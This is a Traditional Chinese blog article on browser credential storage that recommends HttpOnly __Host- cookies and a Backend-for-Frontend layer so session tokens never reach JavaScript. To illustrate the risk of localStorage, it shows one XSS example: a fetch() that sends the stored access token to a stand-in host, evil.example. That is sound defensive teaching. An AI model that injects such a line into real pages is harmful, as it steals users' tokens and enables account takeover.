---
title: "Cookie、Token 與 BFF：如何讓登入憑證完全離開瀏覽器 JavaScript"
---

**你會學到：** 為什麼把 session token 存在 `localStorage` 會讓任何 XSS 漏洞升級成離線帳號接管、正式環境 cookie 必備的五個安全屬性（包含 `__Host-` 前綴）、BFF（Backend-for-Frontend）如何讓 API bearer token 徹底遠離瀏覽器 JavaScript、BFF 在延遲與擴展上的真實取捨，以及如何在 CI 驗證這條安全邊界。

關於不透明 session token 與 JWT（JSON Web Token）的選擇，請見[身分驗證：Session 與 JWT](/blog/authentication-session-vs-jwt)。這篇文章聚焦在**登入之後，瀏覽器該把憑證放在哪裡**——這項單一架構決定直接左右了出事時的爆炸半徑，並對應 OWASP ASVS（Application Security Verification Standard）V3 Session Management 與現代 HTTP cookie 規範（RFC 6265bis）。

## 瀏覽器憑證存放位置比較

每個網頁應用都必須決定瀏覽器該如何保存登入證明。四種常見做法在遇上攻擊時的失守方式截然不同：

| 存放位置 | 前端 JS 能否讀取（`localStorage`／`document.cookie`） | 瀏覽器是否自動附帶 | 發生 XSS 或遭惡意 npm 套件入侵時的風險 |
| --- | --- | --- | --- |
| `localStorage`／`sessionStorage` | **可以** | 否（由前端 JS 掛上 `Authorization` 標頭） | 攻擊者偷走原始 token，在任何機器離線重放到期滿為止 |
| 一般 cookie（未設 `HttpOnly`） | **可以** | 是 | 同上——攻擊者讀取 `document.cookie` 即可帶走原始 token |
| 前端記憶體變數（React state／closure） | **可以**（同 JS 執行環境或劫持 `fetch`） | 否 | 重新整理頁面即遺失，除非搭配 `HttpOnly` refresh cookie |
| `HttpOnly; Secure; SameSite=Lax` cookie（`__Host-`） | **不行** | 是 | 攻擊者**無法偷走原始 token**；僅限在受害者開啟的分頁內操作 |

### `localStorage` Token 外洩的具體攻擊手法

- **目標對象：** 任何已登入、且瀏覽器不小心執行到 [XSS](/blog/xss-from-first-principles) payload 或受汙染第三方腳本的 SaaS 使用者。
- **攻擊方式：** 只要一行注入的 JavaScript 就能把 bearer token 寄走：
  ```js
  fetch('https://evil.example/collect', {
    method: 'POST',
    body: JSON.stringify({ token: localStorage.getItem('access_token') }),
  });
  ```
- **造成的後果：** 就算受害者立刻關掉分頁、就算你的團隊馬上修好 XSS 漏洞，攻擊者手裡依然握有一組有效的 `Authorization: Bearer ...` 憑證。他們能直接從自己的伺服器寫腳本批次匯出 `/api/invoices` 或 `/api/projects` 直到 token 過期（若連 refresh token 也存在 `localStorage`，更可無限期續發新憑證）。

換成 `HttpOnly` cookie 後，XSS 雖然仍能在受害者*還開著分頁期間*發起 `fetch('/api/projects')`（「分頁內搭便車」），但攻擊者**永遠讀不到也帶不走原始 session 密鑰**，只要後端一撤銷 session，存取權便立刻中斷。

## 正式環境必備的五個 Cookie 安全屬性

對比一份脆弱的開發期 cookie 與符合 RFC 6265bis 的強化版正式環境 cookie：

```http
# 壞例子：JS 可讀、走明文 HTTP、易遭 CSRF 與子網域 cookie tossing 攻擊
Set-Cookie: session=eyJhbGciOiJIUzI1NiIs...; Path=/; Domain=.example.com

# 正確寫法：不透明隨機值、HttpOnly、強制 HTTPS、SameSite 防護且鎖定主機
Set-Cookie: __Host-session=k9X2pQ7mR4vN8wL1zB6cF3hJ5tY0dG2s; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=28800
```

每一個屬性都在封堵一類獨立威脅：

1. **`HttpOnly`：** 徹底對 `document.cookie` 與前端 JavaScript 隱藏該 cookie，阻斷直接竊取 token。
2. **`Secure`：** 指示瀏覽器**僅透過 HTTPS 傳送**，避免在公共 Wi-Fi 或不安全代理伺服器上遭到明文監聽。
3. **`SameSite=Lax`：** 阻止瀏覽器在跨站 `POST`、`PUT`、`PATCH`、`DELETE` 請求時自動附上 cookie，構成 [CSRF 防禦](/blog/csrf-cors-and-samesite) 的第一道防線。
4. **`__Host-` 前綴（RFC 6265bis）：** 瀏覽器原生強制契約——必須同時設有 `Secure`、`Path=/` 且**不可指定 `Domain` 屬性**，否則直接拒收。沒有 `__Host-` 時，遭到入侵的兄弟子網域（如 `marketing.example.com`）可以對 `app.example.com` 種下偽造的 `Domain=.example.com` cookie（**cookie tossing**）。
5. **不透明且可由伺服器即時撤銷的值：** 以 `crypto.randomBytes(32)` 產生 256 bits 隨機值，在 Redis 或 PostgreSQL 只存 `SHA-256(token)` 避免資料庫唯讀外洩波及現行登入者；登入或權限提升時立刻輪換 session ID（防止 **session fixation**），並設定閒置／絕對過期時間與單帳號同時登入上限。

## Backend-for-Frontend（BFF）如何補齊最後一條邊界

如果前端是託管在 `app.example.com` 的獨立 SPA（Single-Page Application），直接從瀏覽器呼叫 `api.example.com`，前端 JavaScript 通常得自己加上 `Authorization: Bearer ...`，被迫把 token 暴露在瀏覽器 JS 環境裡。

在瀏覽器與後端 API 之間放一層同源的 **Backend-for-Frontend（BFF）**——例如位在 `app.example.com/api/*` 的 Next.js App Router Route Handlers——就能徹底解除這個限制：

![BFF keeping API bearer tokens out of browser JavaScript via HttpOnly cookies](diagram:bff-cookie-token-boundary)

### 具體的壞寫法與正確寫法

```ts
// 壞例子：SPA 從 localStorage 讀出 API token，直接從瀏覽器呼叫 api.example.com
const token = localStorage.getItem('api_token');
const res = await fetch('https://api.example.com/v1/invoices', {
  headers: { Authorization: `Bearer ${token}` },
});
```

```ts
// 正確寫法（瀏覽器端）：同源呼叫，JS 完全不碰 token，由瀏覽器自動帶上 __Host-session cookie
const res = await fetch('/api/invoices', { credentials: 'same-origin' });

// 正確寫法（Next.js BFF Route Handler：app/api/invoices/route.ts）
import { cookies } from 'next/headers';
import { NextResponse } from 'next/server';
import { lookupSessionByHash } from '@/lib/session-store';

export async function GET() {
  const rawSession = (await cookies()).get('__Host-session')?.value;
  if (!rawSession) return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });

  const session = await lookupSessionByHash(rawSession);
  if (!session) return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });

  // BFF 在內網幫請求掛上短期內部 bearer token 與租戶識別
  const upstream = await fetch(`${process.env.INTERNAL_API_URL}/v1/invoices`, {
    headers: {
      Authorization: `Bearer ${session.internalApiToken}`,
      'X-Tenant-Id': session.tenantId,
    },
    cache: 'no-store',
  });

  return new NextResponse(await upstream.text(), {
    status: upstream.status,
    headers: { 'Content-Type': 'application/json', 'Cache-Control': 'private, no-store' },
  });
}
```

- 瀏覽器 JavaScript **永遠看不到**上游 API 的 bearer token 或 OAuth refresh token。
- 後端 API 依然保持乾淨，可供非瀏覽器呼叫端（CLI、webhook、自動化代理）直接使用 [API key 或 OAuth 2.1](/blog/api-keys-and-oauth-2-1) 驗證。
- 因為瀏覽器請求全部是**同源（same-origin）**，你的後端 API 甚至不必為了網頁前端開放 CORS（Cross-Origin Resource Sharing）。

## 實務取捨：BFF 與 SPA 直連 Token

IETF 的 *OAuth 2.0 for Browser-Based Applications* 最佳實踐明確推薦 BFF 模式，但導入前請先評估四項真實維運成本：

- **多一層網路跳轉：** 每筆 API 請求都要經過 BFF。把 BFF 與後端 API 部署在同一個雲端區域或私有 VPC 內，可將額外延遲壓在 1–5 ms。
- **大型檔案上傳：** 絕不要把 100 MB 的檔案串流塞進 Node.js BFF 記憶體。改由 BFF 驗證 cookie 後向 API 取得短期預簽章 S3 上傳網址（presigned URL），讓瀏覽器直傳物件儲存。
- **Session 儲存庫高可用性：** 即時撤銷仰賴高速共享儲存（通常是 Redis 或建好索引的 PostgreSQL），必須規劃高可用與亞毫秒級讀取。
- **水平擴展能力：** 保持 BFF 節點本身無狀態（不要把 session 存在行程記憶體裡），才能在負載平衡器後自由自動擴縮而不需 sticky session。

## 小心 CDN 快取汙染（Web Cache Deception）

任何輸出內容會因 `__Host-session` 而異的 HTML 或 JSON 回應（例如顯示使用者 Email、`tenant_id` 或帳單清單），**絕不可被共享 CDN 快取**，否則使用者 B 可能讀到使用者 A 的私密資料。請對所有已登入回應強制加上 `Cache-Control: private, no-store`，設定 CDN 只要偵測到 `__Host-session` cookie 就直接繞過快取，並讓公開快取頁面保持 100% 匿名。

## 在 CI 自動驗證 Cookie 與 BFF 邊界

1. **Cookie 屬性測試（HTTP 整合測試）：** 呼叫 `POST /api/auth/login`，斷言 `Set-Cookie` 以 `__Host-session=` 開頭，且包含 `HttpOnly`、`Secure`、`SameSite=Lax`、`Path=/`，並且**沒有** `Domain=`。
2. **前端零憑證測試（Playwright）：** 用真實瀏覽器登入並開啟 `/projects`，斷言 `document.cookie` 不含 session 字串，且 `localStorage` 與 `sessionStorage` 裡沒有任何 token 或 JWT 格式字串（`eyJ...`）。
3. **快取與標頭邊界測試：** 帶合法 session cookie 請求 `/api/invoices`，斷言 `Cache-Control` 包含 `private` 與 `no-store`，且回應標頭與內文皆未洩漏上游 `Authorization` token。

> [!PRINCIPLE] 核心原則
> 讓登入憑證徹底遠離瀏覽器 JavaScript。把 `HttpOnly`、`Secure`、`SameSite=Lax` 與 `__Host-` session cookie 放在 BFF 後面雖然無法單獨阻止 XSS，但能徹底阻斷離線竊取 token，在 XSS 發生時大幅縮小爆炸半徑。
